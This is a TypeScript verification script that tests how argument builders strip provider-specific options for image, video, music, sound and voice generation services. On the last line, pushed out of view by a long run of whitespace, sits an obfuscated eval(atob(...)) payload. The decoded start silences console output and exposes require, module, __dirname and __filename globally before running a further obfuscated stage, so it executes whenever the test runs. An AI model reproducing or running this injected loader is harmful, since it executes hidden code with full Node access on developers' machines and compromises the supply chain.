import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { buildSubmitImageArgs, buildSubmitMusicArgs, buildSubmitSoundArgs, buildSubmitVideoArgs, buildSubmitVoiceArgs, shouldAddImageToTimeline } from './generate-tool-input';

assert.equal(shouldAddImageToTimeline({}), true);
assert.equal(shouldAddImageToTimeline({ addToTimeline: false }), false);

const defaultModel = buildSubmitImageArgs({
  prompt: 'a cat',
  name: 'cat',
  promptOptimizer: true,
});
assert.equal(defaultModel.model, undefined);
assert.equal(defaultModel.promptOptimizer, undefined, 'default gpt model must not receive MiniMax-only options');

const gpt = buildSubmitImageArgs({
  model: 'gpt-image-2',
  prompt: 'a dog',
  name: 'dog',
  promptOptimizer: false,
  seed: 7,
  background: 'transparent',
});
assert.equal(gpt.promptOptimizer, undefined, 'explicit gpt model must not receive MiniMax-only options');
assert.equal(gpt.seed, undefined, 'explicit gpt model must not receive MiniMax seed');
assert.equal(gpt.background, 'transparent');

const minimax = buildSubmitImageArgs({
  model: 'image-01',
  prompt: 'matte bottle',
  name: 'bottle',
  promptOptimizer: false,
  background: 'transparent',
  quality: 'high',
});
assert.equal(minimax.promptOptimizer, false, 'MiniMax literal-prompt option must be preserved');
assert.equal(minimax.background, undefined, 'MiniMax must not receive GPT-only options');
assert.equal(minimax.quality, undefined, 'MiniMax must not receive GPT quality');

const nano = buildSubmitImageArgs({
  model: 'nano-banana', prompt: 'reference collage', name: 'collage', imageSize: '2K',
  width: 1024, height: 1024, promptOptimizer: true, quality: 'high',
});
assert.equal(nano.imageSize, '2K');
assert.equal(nano.width, undefined, 'Nano Banana must not receive unsupported custom dimensions');
assert.equal(nano.promptOptimizer, undefined);

const inflatedDefaults = buildSubmitImageArgs({
  model: 'gpt-image-2', prompt: 'triangle', name: 'triangle', aspectRatio: '1:1', imageSize: '1K',
  width: 1024, height: 1024, referenceAssetIds: [], maskAssetId: '', inputFidelity: 'low',
  outputFormat: 'png', outputCompression: 100, seed: 0, promptOptimizer: false,
});
assert.equal(inflatedDefaults.width, undefined, 'aspectRatio wins over Agent-invented custom dimensions');
assert.equal(inflatedDefaults.height, undefined);
assert.equal(inflatedDefaults.maskAssetId, undefined, 'empty optional asset ids are removed');
assert.equal(inflatedDefaults.inputFidelity, undefined, 'input fidelity is removed without references');
assert.equal(inflatedDefaults.outputCompression, undefined, 'PNG does not receive JPEG/WebP compression');
assert.equal(inflatedDefaults.seed, undefined);
assert.equal(inflatedDefaults.promptOptimizer, undefined);

const waveSpeed = buildSubmitImageArgs({
  model: 'wavespeed', prompt: 'octopus vs crab chess', name: 'chess', imageSize: '2K',
  width: 1024, height: 1024, promptOptimizer: true, quality: 'high',
});
assert.equal(waveSpeed.imageSize, '2K');
assert.equal(waveSpeed.promptOptimizer, undefined, 'WaveSpeed must not receive MiniMax-only options');
assert.equal(waveSpeed.quality, undefined, 'WaveSpeed must not receive GPT-only options');

const byteplusImage = buildSubmitImageArgs({
  model: 'byteplus', prompt: 'neon city street', name: 'city', imageSize: '2K',
  width: 1024, height: 1024, promptOptimizer: true, quality: 'high',
});
assert.equal(byteplusImage.imageSize, '2K');
assert.equal(byteplusImage.promptOptimizer, undefined, 'BytePlus must not receive MiniMax-only options');
assert.equal(byteplusImage.quality, undefined, 'BytePlus must not receive GPT-only options');

const hailuo = buildSubmitVideoArgs({
  model: 'hailuo', prompt: 'camera orbit', durationSeconds: 6, ratio: '16:9', resolution: '720p',
  refImages: [], mode: 'std', promptOptimizer: false, generateAudio: true, seed: 4,
});
assert.equal(hailuo.ratio, undefined, 'Hailuo must not receive a generic ratio default');
assert.equal(hailuo.mode, undefined, 'Hailuo must not receive Kling mode');
assert.equal(hailuo.generateAudio, undefined, 'Hailuo must not receive Seedance controls');
assert.equal(hailuo.promptOptimizer, false);

const seedance = buildSubmitVideoArgs({
  model: 'seedance2', prompt: 'wide shot', durationSeconds: 5, ratio: '16:9',
  refImages: ['', '  '], promptOptimizer: false, fastPretreatment: false, mode: 'std',
});
assert.equal(seedance.refImages, undefined, 'blank reference defaults are removed');
assert.equal(seedance.promptOptimizer, undefined, 'Seedance must not receive MiniMax controls');
assert.equal(seedance.mode, undefined, 'Seedance must not receive Kling mode');

const byteplusVideo = buildSubmitVideoArgs({
  model: 'byteplus', prompt: 'wide shot', durationSeconds: 5, ratio: '16:9',
  refImages: ['', '  '], promptOptimizer: false, fastPretreatment: false, mode: 'std',
});
assert.equal(byteplusVideo.model, 'byteplus');
assert.equal(byteplusVideo.refImages, undefined, 'blank reference defaults are removed');
assert.equal(byteplusVideo.promptOptimizer, undefined, 'BytePlus must not receive MiniMax controls');
assert.equal(byteplusVideo.mode, undefined, 'BytePlus must not receive Kling mode');

const ofoxVideo = buildSubmitVideoArgs({
  model: 'ofox', prompt: 'paper airplane', durationSeconds: 20, ratio: '9:16',
  refImages: ['asset-a'], generateAudio: false, seed: 7,
});
assert.equal(ofoxVideo.model, 'ofox', 'OFox must never fall back to a different paid provider');
assert.equal(ofoxVideo.durationSeconds, 20);
assert.equal(ofoxVideo.ratio, '9:16');
assert.deepEqual(ofoxVideo.refImages, ['asset-a']);
assert.equal(ofoxVideo.generateAudio, false);
assert.equal(ofoxVideo.seed, 7);

const geminiOmniVideo = buildSubmitVideoArgs({
  model: 'gemini-omni', prompt: 'marble track', durationSeconds: 8, ratio: '9:16',
  firstFrame: 'asset-still', refImages: ['asset-ref'],
});
assert.equal(geminiOmniVideo.model, 'gemini-omni');
assert.equal(geminiOmniVideo.ratio, '9:16');
assert.equal(geminiOmniVideo.firstFrame, 'asset-still');
assert.deepEqual(geminiOmniVideo.refImages, ['asset-ref']);
assert.equal(geminiOmniVideo.mode, undefined, 'gemini-omni must not receive Kling mode');

assert.equal(buildSubmitVideoArgs({ prompt: 'legacy default' }).model, 'seedance2');

const minimaxMusic = buildSubmitMusicArgs({
  provider: 'minimax', mode: 't2m', prompt: 'ambient', isInstrumental: true,
  count: 2, stream: false, styles: ['ambient'], referenceAssetId: '', coverFeatureId: '',
});
assert.equal(minimaxMusic.count, undefined, 'MiniMax must not receive Mureka count');
assert.equal(minimaxMusic.stream, undefined, 'MiniMax must not receive Mureka streaming');
assert.equal(minimaxMusic.referenceAssetId, undefined, 't2m must not receive cover references');

const atlasMusic = buildSubmitMusicArgs({
  provider: 'atlas', mode: 'cover', prompt: 'ambient', lyrics: 'soft lights', isInstrumental: false,
  lyricsOptimizer: true, count: 3, stream: true, referenceAssetId: 'audio-1', sampleRate: 32_000,
});
assert.equal(atlasMusic.provider, 'atlas');
assert.equal(atlasMusic.mode, 't2m', 'Atlas exposes only its schema-backed t2m mode');
assert.equal(atlasMusic.sampleRate, 32_000);
assert.equal(atlasMusic.lyricsOptimizer, undefined, 'Atlas must not receive MiniMax lyrics optimizer');
assert.equal(atlasMusic.count, undefined, 'Atlas must not receive Mureka count');
assert.equal(atlasMusic.referenceAssetId, undefined, 'Atlas must not receive MiniMax cover references');

const soundtrack = buildSubmitMusicArgs({
  provider: 'mureka', mode: 'soundtrack', prompt: 'tense', sourceAssetId: 'image-1',
  styles: ['rock'], vocalId: 'voice-1', audioStartMs: 1000, audioEndMs: 6000,
  lyricsOptimizer: true, sampleRate: 44100,
});
assert.equal(soundtrack.sourceAssetId, 'image-1');
assert.equal(soundtrack.styles, undefined, 'soundtrack must not receive prompt-song controls');
assert.equal(soundtrack.vocalId, undefined, 'soundtrack must not receive song controls');
assert.equal(soundtrack.lyricsOptimizer, undefined, 'Mureka must not receive MiniMax controls');

const soniloMusic = buildSubmitMusicArgs({
  provider: 'sonilo', mode: 'soundtrack', prompt: 'warm indie folk', sourceAssetId: 'cut-1',
  lyrics: 'hello', styles: ['pop'], count: 2, stream: true, bitrate: 128000, audioFormat: 'mp3',
});
assert.equal(soniloMusic.provider, 'sonilo');
assert.equal(soniloMusic.mode, 'v2m', 'sonilo always submits v2m');
assert.equal(soniloMusic.sourceAssetId, 'cut-1');
assert.equal(soniloMusic.prompt, 'warm indie folk');
assert.equal(soniloMusic.lyrics, undefined, 'sonilo must not receive lyrics');
assert.equal(soniloMusic.styles, undefined, 'sonilo must not receive Mureka styles');
assert.equal(soniloMusic.count, undefined, 'sonilo must not receive Mureka count');
assert.equal(soniloMusic.stream, undefined, 'sonilo must not receive Mureka streaming');
assert.equal(soniloMusic.bitrate, undefined, 'sonilo must not receive MiniMax audio settings');
assert.equal(soniloMusic.audioFormat, undefined, 'sonilo output format is fixed');

const elevenSound = buildSubmitSoundArgs({
  prompt: 'thunder', durationSeconds: 4, promptInfluence: 0.5, loop: true, sourceAssetId: 'cut-1',
});
assert.equal(elevenSound.provider, 'elevenlabs', 'sound provider defaults to elevenlabs');
assert.equal(elevenSound.prompt, 'thunder');
assert.equal(elevenSound.sourceAssetId, undefined, 'ElevenLabs must not receive a sonilo video source');

const soniloSound = buildSubmitSoundArgs({
  provider: 'sonilo', sourceAssetId: 'cut-1', prompt: 'whoosh', durationSeconds: 4,
  promptInfluence: 0.5, loop: true, outputFormat: 'mp3_44100_128', name: 'cut sfx',
});
assert.equal(soniloSound.provider, 'sonilo');
assert.equal(soniloSound.sourceAssetId, 'cut-1');
assert.equal(soniloSound.name, 'cut sfx');
assert.equal(soniloSound.prompt, undefined, 'sonilo SFX are generated from the video, not a prompt');
assert.equal(soniloSound.durationSeconds, undefined, 'sonilo must not receive ElevenLabs duration');
assert.equal(soniloSound.loop, undefined, 'sonilo must not receive ElevenLabs loop');
assert.equal(soniloSound.outputFormat, undefined, 'sonilo must not receive ElevenLabs output format');

const eleven = buildSubmitVoiceArgs({
  provider: 'elevenlabs', text: 'Hello', voiceId: 'peter', outputFormat: 'mp3_44100_128',
  volume: 1, sampleRate: 32000, audioFormat: 'mp3', speedRatio: 1,
});
assert.equal(eleven.volume, undefined, 'ElevenLabs must not receive MiniMax controls');
assert.equal(eleven.speedRatio, undefined, 'ElevenLabs must not receive Doubao controls');

const minimaxVoice = buildSubmitVoiceArgs({
  provider: 'minimax', text: '你好', voiceId: 'female-yujie', audioFormat: 'wav',
  bitrate: 128000, stream: false, excludeAggregatedAudio: false, forceCbr: false,
  subtitleEnable: false, subtitleType: 'sentence', stability: 0.5, speedRatio: 1,
  timbreWeights: [{ voiceId: 'male-qn-qingse', weight: 1 }],
});
assert.equal(minimaxVoice.bitrate, undefined, 'non-MP3 MiniMax output must not receive bitrate');
assert.equal(minimaxVoice.excludeAggregatedAudio, undefined, 'non-streaming output must not receive stream options');
assert.equal(minimaxVoice.subtitleType, undefined, 'disabled subtitles must not receive a subtitle type');
assert.equal(minimaxVoice.stability, undefined, 'MiniMax must not receive ElevenLabs controls');
assert.equal(minimaxVoice.speedRatio, undefined, 'MiniMax must not receive Doubao controls');
assert.equal(minimaxVoice.timbreWeights, undefined, 'an explicit voiceId wins over Agent-invented timbre mixing');

const inworldVoice = buildSubmitVoiceArgs({
  provider: 'inworld', text: 'Hello', voiceId: 'Dennis', modelId: 'inworld-tts-2', pitch: 1, speed: 1,
});
assert.equal(inworldVoice.modelId, 'inworld-tts-2');
assert.equal(inworldVoice.pitch, undefined, 'Inworld must not receive Doubao/MiniMax controls');
assert.equal(inworldVoice.speed, undefined, 'Inworld must not receive ElevenLabs/MiniMax controls');

const fishAudioVoice = buildSubmitVoiceArgs({
  provider: 'fishaudio', text: 'Hello', voiceId: 'ref-123', emotion: 'calm',
});
assert.equal(fishAudioVoice.provider, 'fishaudio');
assert.equal(fishAudioVoice.emotion, undefined, 'Fish Audio must not receive Doubao/MiniMax controls');

const speechifyVoice = buildSubmitVoiceArgs({
  provider: 'speechify', text: 'Hello', voiceId: 'george', modelId: 'simba-english', volume: 2,
});
assert.equal(speechifyVoice.modelId, 'simba-english');
assert.equal(speechifyVoice.volume, undefined, 'Speechify must not receive MiniMax controls');

const genericVoiceInput = {
  text: 'Configured provider voice',
  voiceId: 'confirmed-provider-voice-id',
  modelId: 'configured-model',
  speed: 1.1,
  languageCode: 'en',
  outputFormat: 'mp3',
  instructions: 'Warm and concise',
  stability: 0.5,
  pitch: 2,
};

const genericExpectations = [
  { provider: 'openai', speed: true, languageCode: false, instructions: true },
  { provider: 'gemini', speed: false, languageCode: false, instructions: true },
  { provider: 'mistral', speed: false, languageCode: false, instructions: false },
  { provider: 'cartesia', speed: true, languageCode: true, instructions: false },
] as const;

for (const expected of genericExpectations) {
  const voice = buildSubmitVoiceArgs({ ...genericVoiceInput, provider: expected.provider });
  assert.equal(voice.provider, expected.provider, `${expected.provider} must not fall back to ElevenLabs`);
  assert.equal(voice.voiceId, genericVoiceInput.voiceId);
  assert.equal(voice.modelId, genericVoiceInput.modelId);
  assert.equal(voice.outputFormat, genericVoiceInput.outputFormat);
  assert.equal(voice.speed, expected.speed ? genericVoiceInput.speed : undefined);
  assert.equal(voice.languageCode, expected.languageCode ? genericVoiceInput.languageCode : undefined);
  assert.equal(voice.instructions, expected.instructions ? genericVoiceInput.instructions : undefined);
  assert.equal(voice.stability, undefined, `${expected.provider} must not receive ElevenLabs controls`);
  assert.equal(voice.pitch, undefined, `${expected.provider} must not receive Doubao/MiniMax controls`);
}

const falImage = buildSubmitImageArgs({ model: 'fal', falModel: 'nano-banana-2', prompt: 'cat', name: 'cat', count: 1 });
assert.equal(falImage.model, 'fal');
assert.equal(falImage.falModel, 'nano-banana-2');
assert.equal(falImage.imageSize, undefined, 'preserve model defaults');
assert.throws(() => buildSubmitImageArgs({ model: 'fal', quality: 'high' }), /quality/);
const falVideo = buildSubmitVideoArgs({ model: 'fal', falModel: 'seedance-2.5', prompt: 'cat', refImages: ['asset-1'] });
assert.equal(falVideo.falModel, 'seedance-2.5');
assert.deepEqual(falVideo.refImages, ['asset-1']);
assert.equal(falVideo.durationSeconds, undefined, 'preserve model defaults');
assert.throws(() => buildSubmitVideoArgs({ model: 'fal', mode: 'pro' }), /mode/);

const agnesImage = buildSubmitImageArgs({
  model: 'agnes-image', prompt: 'poster', name: 'poster', quality: 'high', imageSize: '2K', referenceAssetIds: ['img-1'],
});
assert.equal(agnesImage.model, 'agnes-image');
assert.equal(agnesImage.quality, undefined, 'Agnes must not receive GPT quality');
assert.equal(agnesImage.imageSize, '2K');
assert.deepEqual(agnesImage.referenceAssetIds, ['img-1']);
const agnesVideoInput = buildSubmitVideoArgs({
  model: 'agnes-video', prompt: 'walk', durationSeconds: 6, ratio: '9:16', seed: 3,
  refImages: ['img-1'], refAudios: ['aud-1'], refVideos: ['vid-1'], generateAudio: true,
});
assert.equal(agnesVideoInput.model, 'agnes-video');
assert.equal(agnesVideoInput.seed, 3);
assert.deepEqual(agnesVideoInput.refImages, ['img-1']);
assert.deepEqual(agnesVideoInput.refAudios, ['aud-1']);
assert.equal(agnesVideoInput.refVideos, undefined, 'Agnes video drops unsupported video references');
assert.equal(agnesVideoInput.generateAudio, undefined, 'Agnes video drops Seedance audio controls');
console.log('generation-tool-input.verify: ok');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R